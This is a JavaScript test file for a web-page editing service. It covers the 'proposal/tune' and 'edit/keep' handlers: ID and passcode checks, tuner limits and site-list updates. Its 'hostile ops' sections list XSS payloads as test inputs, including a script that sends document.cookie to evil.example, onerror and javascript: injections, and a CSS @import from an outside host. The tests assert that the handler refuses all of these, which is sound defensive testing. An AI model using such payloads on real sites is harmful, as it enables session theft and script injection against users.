/*
 * Copyright 2026 Adobe. All rights reserved.
 * This file is licensed to you under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License. You may obtain a copy
 * of the License at http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software distributed under
 * the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR REPRESENTATIONS
 * OF ANY KIND, either express or implied. See the License for the specific language
 * governing permissions and limitations under the License.
 */
// handle(): proposal/tune (a change tuned by hand) and edit/keep (edits made on the page), against an in-memory store.
import { test, describe } from 'node:test';
import assert from 'node:assert/strict';
import { makeCtx, post, seedThread, stored, MODEL_OPS, TUNERS, THREADS_KEY, SITE_KEY, PID, URL_ATTEND } from './helpers.mjs';

const seeded = (opts = {}, more = {}) => makeCtx({ seed: { [THREADS_KEY]: [seedThread(opts)], ...(more.seed || {}) }, env: more.env || {} });
const star = (threads) => threads[0].entries.find((e) => e.id === 'e_star1');
const TUNED_STYLE = { op: 'style', css: '.ev-hero h1 { font-size: 80px; }' };
const tuneBody = (more = {}) => ({ threadId: 't_seed1', entryId: 'e_star1', tuners: [{ ...TUNERS()[0], value: 80 }], tuned: ['Title size 64 → 80 px'], ops: [TUNED_STYLE, MODEL_OPS()[1], MODEL_OPS()[2]], ...more });
// nothing written, and what is stored is byte for byte what it was
// (a wrong passcode that was tried is counted as an attempt of its caller: the one thing a refusal writes)
const untouched = (ctx, before) => { assert.deepEqual(ctx.store.puts.filter((k) => !k.startsWith('attempts:')), []); assert.equal(ctx.store.raw(THREADS_KEY), before); };
const siteRow = (id, more = {}) => ({ proposalId: id, threadId: 't_seed1', page: PID, pageUrl: URL_ATTEND, level: 'block', block: 'ev-hero', ops: MODEL_OPS(), note: 'Made the title bigger.', shown: true, at: '2026-11-10T10:00:01.000Z', ...more });

describe('proposal/tune', () => {
  test('the ops are replaced in place and Stardust\'s kept as base; the client\'s base is ignored', async () => {
    const ctx = seeded(); const r = await post(ctx, 'proposal/tune', tuneBody({ base: [{ op: 'script', js: 'alert(1)' }] }));
    assert.equal(r.status, 200); const e = star(await stored(ctx)); assert.equal((await stored(ctx))[0].entries.length, 2, 'never a new entry');
    assert.equal(e.proposal.id, 'p_seed1'); assert.deepEqual(e.proposal.ops, [TUNED_STYLE, MODEL_OPS()[1], MODEL_OPS()[2]]); assert.deepEqual(e.proposal.base, MODEL_OPS());
    assert.equal(e.proposal.tuned, true); assert.equal(e.proposal.note, 'Made the title bigger. · tuned'); assert.deepEqual(e.tuned, ['Title size 64 → 80 px']); assert.equal(e.tuners[0].value, 80); assert.ok(e.updatedAt);
    assert.deepEqual(r.body.entry, e); assert.equal(r.body.thread.id, 't_seed1'); });
  test('a second tuning keeps the first base, and the note says tuned once', async () => {
    const ctx = seeded(); await post(ctx, 'proposal/tune', tuneBody());
    const again = { op: 'style', css: '.ev-hero h1 { font-size: 96px; }' }; const r = await post(ctx, 'proposal/tune', tuneBody({ ops: [again, MODEL_OPS()[2]], base: [again], tuned: ['Title size 64 → 96 px'] }));
    assert.equal(r.status, 200); const e = star(await stored(ctx)); assert.deepEqual(e.proposal.ops, [again, MODEL_OPS()[2]]); assert.deepEqual(e.proposal.base, MODEL_OPS()); assert.equal(e.proposal.note, 'Made the title bigger. · tuned'); });
  test('an op of the base passes again after it left the ops (back to Stardust\'s change)', async () => {
    const ctx = seeded(); await post(ctx, 'proposal/tune', tuneBody({ ops: [TUNED_STYLE] }));
    const r = await post(ctx, 'proposal/tune', tuneBody({ ops: MODEL_OPS(), tuned: [] })); assert.equal(r.status, 200);
    const e = star(await stored(ctx)); assert.deepEqual(e.proposal.ops, MODEL_OPS()); assert.equal(e.proposal.tuned, false); assert.equal(e.proposal.note, 'Made the title bigger.'); });
  test('without ops only the tuner set is kept', async () => {
    const ctx = seeded(); const r = await post(ctx, 'proposal/tune', tuneBody({ ops: undefined })); assert.equal(r.status, 200);
    const e = star(await stored(ctx)); assert.deepEqual(e.proposal.ops, MODEL_OPS()); assert.equal(e.proposal.base, undefined); assert.equal(e.tuners[0].value, 80); });
  test('the tuner set goes through tunerList: 24 at most, bad ones out', async () => {
    const all = (n) => Array.from({ length: n }, (_, i) => ({ selector: `h1.x${i}`, property: 'font-size' }));
    for (const [n, kept] of [[24, 24], [25, 24]]) { const ctx = seeded(); await post(ctx, 'proposal/tune', tuneBody({ tuners: [{ selector: 'h1', property: 'transform' }, { selector: 'h1 { }', property: 'gap' }, ...all(n)] }));
      const e = star(await stored(ctx)); assert.equal(e.tuners.length, kept, String(n)); assert.equal(e.tuners[0].property, 'font-size'); } });
  test('a keyword chosen by hand is kept with the set; one off its list is not', async () => {
    const ctx = seeded(); await post(ctx, 'proposal/tune', tuneBody({ tuners: [TUNERS()[0], { selector: 'h1', property: 'text-transform', kind: 'choice', value: 'uppercase', from: 'none' }, { selector: 'h1', property: 'display', kind: 'choice', value: 'sideways', from: 'block' }] })); assert.deepEqual(star(await stored(ctx)).tuners.map((x) => [x.property, x.kind, x.value]), [['font-size', undefined, 64], ['text-transform', 'choice', 'uppercase']]); });
  test('where the hand last moved a tuner is kept: on the page or in the card, nothing else', async () => {
    const ctx = seeded(); await post(ctx, 'proposal/tune', tuneBody({ tuners: [{ ...TUNERS()[0], by: 'page' }, { selector: 'h1', property: 'color', value: 'red', by: 'card' }, { selector: 'h1', kind: 'text', value: 'New', by: 'page' }, { selector: 'h2', property: 'gap', by: 'someone' }] }));
    assert.deepEqual(star(await stored(ctx)).tuners.map((x) => x.by), ['page', 'card', 'page', undefined]); });
  test('words over a text with a comment or a link that runs: kept, only the start is not; words that hold it are refused, never answered ok and lost', async () => {
    const set = (over) => tuneBody({ sayLost: true, tuners: [{ selector: 'p', kind: 'text', value: 'New words', from: 'Words <!-- note --> here', ...over }], tuned: ['Words'], ops: [{ op: 'content', target: 'p', html: 'New words' }] });
    const ctx = seeded(); const r = await post(ctx, 'proposal/tune', set({})); assert.equal(r.status, 200); const [tn] = star(await stored(ctx)).tuners; assert.deepEqual([tn.value, tn.from], ['New words', null]);
    const link = '<a href="javascript:void(0)">here</a>'; const back = await post(ctx, 'proposal/tune', { ...set({ value: link, from: link }), ops: [] }); assert.equal(back.status, 200, 'put back to what the page had');
    const no = seeded(); const before = no.store.raw(THREADS_KEY); const bad = await post(no, 'proposal/tune', set({ value: link })); assert.equal(bad.status, 400); assert.match(bad.body.error, /cannot be kept/); untouched(no, before); });
  test('without sayLost (today\'s interface) the same requests get the old answers: ok, the set taken for one retired', async () => {
    const link = '<a href="javascript:void(0)">here</a>';
    for (const over of [{ value: 'New words', from: 'Words <!-- note --> here' }, { value: link, from: link }, { value: link, from: 'Old' }]) { const ctx = seeded(); const r = await post(ctx, 'proposal/tune', tuneBody({ tuners: [{ selector: 'p', kind: 'text', ...over }], ops: [{ op: 'content', target: 'p', html: 'New words' }] }));
      assert.equal(r.status, 200, JSON.stringify(over)); const e = star(await stored(ctx)); assert.equal(e.tuners, undefined); assert.deepEqual(e.proposal.ops, MODEL_OPS()); } });
  test('an entry made by hand takes a set, its change stored with it, and the page joins the site\'s pages', async () => {
    const ctx = seeded({ proposal: false, tuners: false }); const add = await post(ctx, 'thread/add', { threadId: 't_seed1', entries: [{ author: 'stardust', kind: 'hand', text: '' }] }); const e = add.body.thread.entries.at(-1); assert.equal(e.kind, 'hand');
    assert.deepEqual((await stored(ctx, 'sitepages:main--demo--example.aem.page') || []).map((p) => p.pid), [PID]);
    const r = await post(ctx, 'proposal/tune', { threadId: 't_seed1', entryId: e.id, tuners: [{ selector: 'h1', kind: 'text', value: 'New words', from: 'Old' }], tuned: ['Words'], ops: [{ op: 'content', target: 'h1', html: 'New words' }], proposalId: 'ptab12cd' }); assert.equal(r.status, 200, JSON.stringify(r.body)); assert.equal(r.body.entry.proposal.kind, 'tuned'); });
  test('a tuning notes the page for the site only when it is sent with learn, and with ops', async () => {
    const pages = async (over) => { const ctx = seeded(); await post(ctx, 'proposal/tune', tuneBody(over)); return (await stored(ctx, 'sitepages:main--demo--example.aem.page') || []).map((p) => p.pid); };
    assert.deepEqual(await pages({ ops: [TUNED_STYLE] }), [], 'as today'); assert.deepEqual(await pages({ ops: undefined, learn: true }), []); assert.deepEqual(await pages({ ops: [TUNED_STYLE], learn: true }), [PID]); });
  test('tuned lines: one for each slider kept, 24 at most, 120 characters each', async () => {
    const ctx = seeded(); await post(ctx, 'proposal/tune', tuneBody({ tuned: Array.from({ length: 30 }, () => 'x'.repeat(300)) })); const e = star(await stored(ctx)); assert.equal(e.tuned.length, 24); assert.equal(e.tuned[0].length, 120); });

  describe('an empty tuner list retires the set', () => {
    for (const tuners of [[], undefined, [{ selector: 'h1', property: 'transform' }]]) test(`tuners: ${JSON.stringify(tuners)}`, async () => {
      const ctx = seeded(); await post(ctx, 'proposal/tune', tuneBody()); const r = await post(ctx, 'proposal/tune', tuneBody({ tuners, ops: [{ op: 'style', css: 'x{}' }] }));
      assert.equal(r.status, 200); const e = star(await stored(ctx)); assert.ok(!('tuners' in e)); assert.ok(!('tuned' in e)); assert.ok(!('tuners' in r.body.entry));
      assert.deepEqual(e.proposal.ops, [TUNED_STYLE, MODEL_OPS()[1], MODEL_OPS()[2]], 'the change itself stays as it was'); assert.deepEqual(e.proposal.base, MODEL_OPS()); }); });

  describe('a tuners-only entry', () => {
    test('gets a fresh pt… proposal the first time a tuner moves', async () => {
      const ctx = seeded({ proposal: false }); const r = await post(ctx, 'proposal/tune', tuneBody({ ops: [TUNED_STYLE], proposalId: 'ptk3x9a2' })); assert.equal(r.status, 200);
      const e = star(await stored(ctx)); assert.deepEqual(e.proposal, { id: 'ptk3x9a2', ops: [TUNED_STYLE], base: [], note: 'Tuned by hand · tuned', kind: 'tuned', shown: true, tuned: true }); });
    for (const proposalId of [undefined, '', 'p_seed1', 'pt', 'ptab', 'PTABCDEF', 'pt-abcd', 'peabcdef', `pt${'a'.repeat(25)}`, { id: 'ptabcdef' }]) test(`a bad id is refused: ${JSON.stringify(proposalId)}`, async () => {
      const ctx = seeded({ proposal: false }); const before = ctx.store.raw(THREADS_KEY); const r = await post(ctx, 'proposal/tune', tuneBody({ ops: [TUNED_STYLE], proposalId }));
      assert.equal(r.status, 400); assert.match(r.body.error, /needs its id/); untouched(ctx, before); });
    test('holds nothing yet: a script is refused', async () => { const ctx = seeded({ proposal: false }); const before = ctx.store.raw(THREADS_KEY); const r = await post(ctx, 'proposal/tune', tuneBody({ proposalId: 'ptk3x9a2' })); assert.equal(r.status, 400); untouched(ctx, before); });
    test('the next tuning edits that proposal, whatever id is sent', async () => {
      const ctx = seeded({ proposal: false }); await post(ctx, 'proposal/tune', tuneBody({ ops: [TUNED_STYLE], proposalId: 'ptk3x9a2' }));
      const next = { op: 'style', css: 'h1{font-size:90px}' }; await post(ctx, 'proposal/tune', tuneBody({ ops: [next], proposalId: 'ptother99' }));
      const e = star(await stored(ctx)); assert.equal(e.proposal.id, 'ptk3x9a2'); assert.deepEqual(e.proposal.ops, [next]); assert.deepEqual(e.proposal.base, []); });
    test('a set that tunes an earlier answer\'s change (tunes) edits that proposal', async () => {
      const t = seedThread({ tuners: false }); t.entries.push({ id: 'e_star2', author: 'stardust', text: 'Tune the size below.', at: '2026-11-10T10:01:00.000Z', tuners: TUNERS(), tunes: 'p_seed1' });
      const ctx = makeCtx({ seed: { [THREADS_KEY]: [t] } }); const r = await post(ctx, 'proposal/tune', tuneBody({ entryId: 'e_star2' })); assert.equal(r.status, 200);
      const [th] = await stored(ctx); assert.deepEqual(star([th]).proposal.ops, [TUNED_STYLE, MODEL_OPS()[1], MODEL_OPS()[2]]); assert.deepEqual(star([th]).proposal.base, MODEL_OPS()); assert.ok(!th.entries[2].proposal); assert.equal(th.entries[2].tuners[0].value, 80); });
  });

  describe('which entry', () => {
    test('a Stardust entry without tuners may take a set made on the page', async () => { const ctx = seeded({ tuners: false }); const r = await post(ctx, 'proposal/tune', tuneBody({ tuners: [{ kind: 'text', selector: '.ev-hero h1', value: 'New words', from: 'Old words' }], ops: [...MODEL_OPS(), { op: 'content', target: '.ev-hero h1', html: 'New words' }] })); assert.equal(r.status, 200); assert.equal(star(await stored(ctx)).tuners[0].kind, 'text'); });
    test('the designer\'s entry has no tuners: 404', async () => { const ctx = seeded(); const before = ctx.store.raw(THREADS_KEY); const r = await post(ctx, 'proposal/tune', tuneBody({ entryId: 'e_des1' })); assert.equal(r.status, 404); untouched(ctx, before); });
    test('no such entry, no such thread: 404', async () => { const ctx = seeded(); assert.equal((await post(ctx, 'proposal/tune', tuneBody({ entryId: 'e_none' }))).status, 404); assert.equal((await post(ctx, 'proposal/tune', tuneBody({ threadId: 't_none' }))).status, 404); assert.deepEqual(ctx.store.puts, []); });
    test('no page: 404', async () => { const ctx = seeded(); const r = await post(ctx, 'proposal/tune', tuneBody({ url: '' })); assert.equal(r.status, 404); assert.deepEqual(ctx.store.puts, []); });
    test('the designer\'s space has its own threads', async () => {
      const ctx = makeCtx({ seed: { [THREADS_KEY]: [seedThread()], [`${THREADS_KEY}:space1234`]: [seedThread()] } }); const before = ctx.store.raw(THREADS_KEY);
      const r = await post(ctx, 'proposal/tune', tuneBody({ space: 'space1234' })); assert.equal(r.status, 200); assert.equal(ctx.store.raw(THREADS_KEY), before); assert.deepEqual(star(await stored(ctx, `${THREADS_KEY}:space1234`)).proposal.base, MODEL_OPS()); });
  });

  describe('a block reach updates the site\'s list', () => {
    const reach = { level: 'block', block: 'ev-hero' };
    test('the change\'s row gets the tuned ops and note; the others stay', async () => {
      const other = siteRow('p_other', { threadId: 't_x', note: 'Other' }); const ctx = seeded({ reach }, { seed: { [SITE_KEY]: [other, siteRow('p_seed1')] } });
      const r = await post(ctx, 'proposal/tune', tuneBody()); assert.equal(r.status, 200); const list = await stored(ctx, SITE_KEY); assert.equal(list.length, 2); assert.deepEqual(list[0], other);
      assert.deepEqual(list[1], siteRow('p_seed1', { ops: [TUNED_STYLE, MODEL_OPS()[1], MODEL_OPS()[2]], note: 'Made the title bigger. · tuned' })); });
    test('a row that is missing is added', async () => {
      const ctx = seeded({ reach }); await post(ctx, 'proposal/tune', tuneBody()); const list = await stored(ctx, SITE_KEY); assert.equal(list.length, 1);
      const { at, ...row } = list[0]; assert.ok(at); assert.deepEqual(row, { proposalId: 'p_seed1', threadId: 't_seed1', page: PID, pageUrl: URL_ATTEND, level: 'block', block: 'ev-hero', ops: [TUNED_STYLE, MODEL_OPS()[1], MODEL_OPS()[2]], note: 'Made the title bigger. · tuned', shown: true }); });
    test('a hidden change is added as hidden', async () => { const t = seedThread({ reach }); t.entries[1].proposal.shown = false; const ctx = makeCtx({ seed: { [THREADS_KEY]: [t] } }); await post(ctx, 'proposal/tune', tuneBody()); assert.equal((await stored(ctx, SITE_KEY))[0].shown, false); });
    test('a fresh pt… proposal takes the reach it is sent, and its row', async () => {
      const ctx = seeded({ proposal: false }); await post(ctx, 'proposal/tune', tuneBody({ ops: [TUNED_STYLE], proposalId: 'ptk3x9a2', reach: { level: 'style' } }));
      assert.deepEqual(star(await stored(ctx)).proposal.reach, { level: 'style', block: null }); const list = await stored(ctx, SITE_KEY); assert.equal(list.length, 1); assert.equal(list[0].proposalId, 'ptk3x9a2'); assert.equal(list[0].level, 'style'); assert.deepEqual(list[0].ops, [TUNED_STYLE]); });
    test('a reach that is not one (a block without a name, another level) is none', async () => {
      for (const bad of [{ level: 'block' }, { level: 'block', block: 'Ev Hero!' }, { level: 'element' }, 'block']) { const ctx = seeded({ proposal: false }); await post(ctx, 'proposal/tune', tuneBody({ ops: [TUNED_STYLE], proposalId: 'ptk3x9a2', reach: bad })); assert.ok(!('reach' in star(await stored(ctx)).proposal)); assert.equal(await stored(ctx, SITE_KEY), null); } });
    test('an existing proposal keeps its own reach: the one sent is ignored', async () => { const ctx = seeded(); await post(ctx, 'proposal/tune', tuneBody({ reach })); assert.ok(!('reach' in star(await stored(ctx)).proposal)); assert.equal(await stored(ctx, SITE_KEY), null); });
    test('a version branch keeps its own list', async () => { const url = 'https://sl-warmer--demo--example.aem.page/attend'; const pid = 'u_sl_warmer_demo_example_aem_page_attend';
      const ctx = makeCtx({ seed: { [`threads:${pid}`]: [seedThread({ reach })] } }); const r = await post(ctx, 'proposal/tune', tuneBody({ url })); assert.equal(r.status, 200); assert.equal((await stored(ctx, `${SITE_KEY}@sl-warmer`)).length, 1); assert.equal(await stored(ctx, SITE_KEY), null); });
  });

  describe('hostile ops: 400, and the stored thread is unchanged', () => {
    const hostile = { 'a new script': { op: 'script', js: 'fetch("//evil.example/?c=" + document.cookie)' }, 'a new insert': { op: 'insert', parent: 'body', position: 'beforeend', html: '<p>x</p>' }, 'a new move': { op: 'move', target: 'h1', parent: 'footer', position: 'beforeend' },
      'Stardust\'s script, edited': { ...MODEL_OPS()[2], js: `${MODEL_OPS()[2].js}; alert(1)` }, 'words with a script': { op: 'content', target: 'h1', html: '<script>alert(1)</script>' }, 'words with a handler': { op: 'content', target: 'h1', html: '<img src=x onerror=alert(1)>' }, 'a javascript: link': { op: 'content', target: 'h1', html: '<a href="javascript:alert(1)">x</a>' },
      'an href': { op: 'attr', target: 'a', set: { href: 'https://evil.example/' } }, 'a javascript: src': { op: 'attr', target: 'img', set: { src: 'javascript:alert(1)' } }, 'css with @import': { op: 'style', css: '@import url(//evil.example/x.css);' }, 'css that closes the style': { op: 'style', css: '</style><script>alert(1)</script>' }, 'a selector with a rule': { op: 'content', target: 'h1 { } body', html: 'x' }, 'not an op': 'style' };
    for (const [name, op] of Object.entries(hostile)) test(name, async () => { const ctx = seeded({ reach: { level: 'block', block: 'ev-hero' } }, { seed: { [SITE_KEY]: [siteRow('p_seed1')] } }); const before = ctx.store.raw(THREADS_KEY), site = ctx.store.raw(SITE_KEY);
      const r = await post(ctx, 'proposal/tune', tuneBody({ ops: [TUNED_STYLE, op] })); assert.equal(r.status, 400); assert.ok(r.body.error); untouched(ctx, before); assert.equal(ctx.store.raw(SITE_KEY), site); });
    test('more than 200 ops', async () => { const ctx = seeded(); const before = ctx.store.raw(THREADS_KEY); const r = await post(ctx, 'proposal/tune', tuneBody({ ops: Array(201).fill(TUNED_STYLE) })); assert.equal(r.status, 400); assert.match(r.body.error, /too many/); untouched(ctx, before); });
    test('an oversized change', async () => { const ctx = seeded(); const before = ctx.store.raw(THREADS_KEY); const big = { op: 'style', css: 'a'.repeat(110000) }; const r = await post(ctx, 'proposal/tune', tuneBody({ ops: [big, big, big, big] })); assert.equal(r.status, 400); assert.match(r.body.error, /too large/); untouched(ctx, before); });
    test('after a refusal the same change still tunes', async () => { const ctx = seeded(); await post(ctx, 'proposal/tune', tuneBody({ ops: [{ op: 'script', js: '1' }] })); const r = await post(ctx, 'proposal/tune', tuneBody()); assert.equal(r.status, 200); assert.deepEqual(star(await stored(ctx)).proposal.base, MODEL_OPS()); });
  });

  describe('the passcode (env.SL_CODE)', () => {
    const env = { SL_CODE: 'demo-2026' };
    for (const code of [undefined, '', 'wrong', 'demo-2027', 'demo-2026 ', 'DEMO-2026', ['demo-2026'], 12345678]) test(`code ${JSON.stringify(code)}: 401, nothing written`, async () => { const ctx = seeded({}, { env }); const before = ctx.store.raw(THREADS_KEY); const r = await post(ctx, 'proposal/tune', tuneBody({ code })); assert.equal(r.status, 401); assert.equal(r.body.error, 'passcode'); untouched(ctx, before); });
    test('the right code passes', async () => { const ctx = seeded({}, { env }); const r = await post(ctx, 'proposal/tune', tuneBody({ code: 'demo-2026' })); assert.equal(r.status, 200); assert.deepEqual(star(await stored(ctx)).proposal.base, MODEL_OPS()); });
    test('no SL_CODE: no code needed', async () => { const ctx = seeded(); assert.equal((await post(ctx, 'proposal/tune', tuneBody())).status, 200); });
    test('the passcode is asked before the thread is looked up', async () => { const ctx = seeded({}, { env }); assert.equal((await post(ctx, 'proposal/tune', tuneBody({ threadId: 't_none' }))).status, 401); });
  });
});

describe('edit/keep', () => {
  const STYLE = { op: 'style', css: '.ev-hero h1 { letter-spacing: 2px; }' }; const WORDS = { op: 'content', target: '.ev-hero h1', html: 'See you in <em>Los Angeles</em>' };
  const keepBody = (more = {}) => ({ threadId: 't_seed1', entryId: 'edk3x9a2', proposalId: 'pek3x9a2', lines: ['Title: letter spacing 2 px', 'Title: words'], ops: [STYLE, WORDS], edits: 3, live: true, ...more });
  const edit = (threads) => threads[0].entries.find((e) => e.id === 'edk3x9a2');

  test('a stretch of edits becomes one entry with its proposal, under the ids sent', async () => {
    const ctx = seeded(); const r = await post(ctx, 'edit/keep', keepBody()); assert.equal(r.status, 200); const threads = await stored(ctx); assert.equal(threads[0].entries.length, 3); const e = edit(threads);
    assert.equal(e.author, 'designer'); assert.equal(e.text, 'Title: letter spacing 2 px\nTitle: words'); assert.deepEqual(e.edit, { lines: ['Title: letter spacing 2 px', 'Title: words'], edits: 3, live: true });
    assert.deepEqual(e.proposal, { id: 'pek3x9a2', ops: [STYLE, WORDS], note: 'Edited on the page: Title: letter spacing 2 px; Title: words', kind: 'edit', shown: true }); assert.deepEqual(r.body.entry, e); assert.deepEqual(star(threads).proposal.ops, MODEL_OPS(), 'the other entries are not touched'); });
  test('the next keep updates the entry in place and keeps whether it is shown', async () => {
    const ctx = seeded(); await post(ctx, 'edit/keep', keepBody()); const threads = await stored(ctx); edit(threads).proposal.shown = false; await ctx.store.put(THREADS_KEY, threads);
    const r = await post(ctx, 'edit/keep', keepBody({ ops: [STYLE], lines: ['Title: letter spacing 2 px'], edits: 0, live: false })); assert.equal(r.status, 200); const after = await stored(ctx); assert.equal(after[0].entries.length, 3);
    const e = edit(after); assert.deepEqual(e.proposal.ops, [STYLE]); assert.equal(e.proposal.shown, false); assert.deepEqual(e.edit, { lines: ['Title: letter spacing 2 px'], edits: 1, live: false }); });
  test('no lines: a plain text; lines are cut (40 lines, 160 characters)', async () => {
    const ctx = seeded(); await post(ctx, 'edit/keep', keepBody({ lines: undefined })); assert.equal(edit(await stored(ctx)).text, 'Edited on the page');
    await post(ctx, 'edit/keep', keepBody({ lines: Array.from({ length: 50 }, () => 'x'.repeat(200)) })); const e = edit(await stored(ctx)); assert.equal(e.edit.lines.length, 40); assert.equal(e.edit.lines[0].length, 160); });
  test('ops the entry already holds pass as they are', async () => {
    const t = seedThread(); const held = { op: 'insert', parent: '.ev-hero', position: 'beforeend', html: '<hr>' }; t.entries.push({ id: 'edk3x9a2', author: 'designer', at: '2026-11-10T10:02:00.000Z', text: 'x', proposal: { id: 'pek3x9a2', ops: [held], kind: 'edit', shown: true } });
    const ctx = makeCtx({ seed: { [THREADS_KEY]: [t] } }); const r = await post(ctx, 'edit/keep', keepBody({ ops: [held, STYLE] })); assert.equal(r.status, 200); assert.deepEqual(edit(await stored(ctx)).proposal.ops, [held, STYLE]); });
  test('Stardust\'s ops are not held for an edit: its script is refused there', async () => { const ctx = seeded(); const before = ctx.store.raw(THREADS_KEY); const r = await post(ctx, 'edit/keep', keepBody({ ops: [MODEL_OPS()[2]] })); assert.equal(r.status, 400); untouched(ctx, before); });

  describe('ids', () => {
    for (const [entryId, proposalId] of [[undefined, 'pek3x9a2'], ['edk3x9a2', undefined], ['e_star1', 'pek3x9a2'], ['edk3x9a2', 'p_seed1'], ['edk3x9a2', 'ptk3x9a2'], ['ed', 'pe'], ['edabc', 'peabc'], ['EDK3X9A2', 'pek3x9a2'], ['ed-k3x9a2', 'pek3x9a2'], [`ed${'a'.repeat(25)}`, 'pek3x9a2']])
      test(`refused: ${JSON.stringify(entryId)} / ${JSON.stringify(proposalId)}`, async () => { const ctx = seeded(); const before = ctx.store.raw(THREADS_KEY); const r = await post(ctx, 'edit/keep', keepBody({ entryId, proposalId })); assert.equal(r.status, 400); assert.match(r.body.error, /needs its ids/); untouched(ctx, before); });
    test('no such thread: 404; no page: 404', async () => { const ctx = seeded(); assert.equal((await post(ctx, 'edit/keep', keepBody({ threadId: 't_none' }))).status, 404); assert.equal((await post(ctx, 'edit/keep', keepBody({ url: '' }))).status, 404); assert.deepEqual(ctx.store.puts, []); });
  });

  describe('no ops left removes the entry', () => {
    for (const ops of [[], undefined, 'none']) test(`ops: ${JSON.stringify(ops)}`, async () => {
      const ctx = seeded(); await post(ctx, 'edit/keep', keepBody({ reach: { level: 'block', block: 'ev-hero' } })); assert.equal((await stored(ctx, SITE_KEY)).length, 1);
      const r = await post(ctx, 'edit/keep', keepBody({ ops })); assert.equal(r.status, 200); assert.equal(r.body.entry, null); const threads = await stored(ctx); assert.equal(threads[0].entries.length, 2); assert.equal(edit(threads), undefined); assert.deepEqual(await stored(ctx, SITE_KEY), [], 'and its row leaves the site\'s list'); });
    test('an entry that never was: still fine', async () => { const ctx = seeded(); const r = await post(ctx, 'edit/keep', keepBody({ ops: [] })); assert.equal(r.status, 200); assert.equal((await stored(ctx))[0].entries.length, 2); });
  });

  describe('reach', () => {
    test('a block reach puts the edit in the site\'s list; the other rows stay', async () => {
      const other = siteRow('p_other'); const ctx = seeded({}, { seed: { [SITE_KEY]: [other] } }); await post(ctx, 'edit/keep', keepBody({ reach: { level: 'block', block: 'ev-hero', css: 'ignored' } }));
      assert.deepEqual(edit(await stored(ctx)).proposal.reach, { level: 'block', block: 'ev-hero' }); const list = await stored(ctx, SITE_KEY); assert.equal(list.length, 2); assert.deepEqual(list[0], other);
      const { at, ...row } = list[1]; assert.ok(at); assert.deepEqual(row, { proposalId: 'pek3x9a2', threadId: 't_seed1', page: PID, pageUrl: URL_ATTEND, level: 'block', block: 'ev-hero', ops: [STYLE, WORDS], note: 'Edited on the page: Title: letter spacing 2 px; Title: words', shown: true }); });
    test('kept again: one row, with the new ops', async () => { const ctx = seeded(); const reach = { level: 'style' }; await post(ctx, 'edit/keep', keepBody({ reach })); await post(ctx, 'edit/keep', keepBody({ reach, ops: [STYLE] })); const list = await stored(ctx, SITE_KEY); assert.equal(list.length, 1); assert.deepEqual(list[0].ops, [STYLE]); assert.equal(list[0].level, 'style'); });
    test('kept again for this element only: the row goes', async () => { const ctx = seeded(); await post(ctx, 'edit/keep', keepBody({ reach: { level: 'block', block: 'ev-hero' } })); await post(ctx, 'edit/keep', keepBody()); assert.deepEqual(await stored(ctx, SITE_KEY), []); assert.ok(!('reach' in edit(await stored(ctx)).proposal)); });
  });

  describe('hostile ops: 400, and the stored thread is unchanged', () => {
    const hostile = { 'a script': { op: 'script', js: 'alert(1)' }, 'an insert': { op: 'insert', parent: 'body', position: 'beforeend', html: '<p>x</p>' }, 'a move': { op: 'move', target: 'h1', parent: 'footer', position: 'beforeend' }, 'words with a script': { op: 'content', target: 'h1', html: 'x<script src=//evil.example/x.js></script>' }, 'words with a handler': { op: 'content', target: 'h1', html: '<b onclick="x()">x</b>' }, 'a javascript: link': { op: 'content', target: 'h1', html: '<a href="javascript:x()">x</a>' },
      'an href': { op: 'attr', target: 'a', set: { href: '/elsewhere' } }, 'a javascript: src': { op: 'attr', target: 'img', set: { src: ' javascript:alert(1)' } }, 'css with @import': { op: 'style', css: 'a{} @import "x.css";' }, 'css that closes the style': { op: 'style', css: 'a{}</style>' }, 'a selector with a rule': { op: 'attr', target: 'img{}', set: { alt: 'x' } } };
    for (const [name, op] of Object.entries(hostile)) {
      test(`${name}, on a new entry`, async () => { const ctx = seeded(); const before = ctx.store.raw(THREADS_KEY); const r = await post(ctx, 'edit/keep', keepBody({ ops: [STYLE, op], reach: { level: 'style' } })); assert.equal(r.status, 400); assert.ok(r.body.error); untouched(ctx, before); assert.equal(ctx.store.raw(SITE_KEY), null); });
      test(`${name}, on a kept entry`, async () => { const ctx = seeded(); await post(ctx, 'edit/keep', keepBody()); const before = ctx.store.raw(THREADS_KEY); ctx.store.puts.length = 0; const r = await post(ctx, 'edit/keep', keepBody({ ops: [op] })); assert.equal(r.status, 400); untouched(ctx, before); }); }
    test('more than 200 ops; an oversized change', async () => { const ctx = seeded(); const before = ctx.store.raw(THREADS_KEY); assert.equal((await post(ctx, 'edit/keep', keepBody({ ops: Array(201).fill(STYLE) }))).status, 400); const big = { op: 'style', css: 'a'.repeat(110000) }; assert.equal((await post(ctx, 'edit/keep', keepBody({ ops: [big, big, big, big] }))).status, 400); untouched(ctx, before); });
  });

  describe('the passcode (env.SL_CODE)', () => {
    const env = { SL_CODE: 'demo-2026' };
    for (const code of [undefined, 'wrong', 'demo-2027', 'demo-20260']) test(`code ${JSON.stringify(code)}: 401, nothing written`, async () => { const ctx = seeded({}, { env }); const before = ctx.store.raw(THREADS_KEY); const r = await post(ctx, 'edit/keep', keepBody({ code })); assert.equal(r.status, 401); assert.equal(r.body.error, 'passcode'); untouched(ctx, before); });
    test('the right code passes', async () => { const ctx = seeded({}, { env }); const r = await post(ctx, 'edit/keep', keepBody({ code: 'demo-2026' })); assert.equal(r.status, 200); assert.ok(edit(await stored(ctx))); });
  });
});
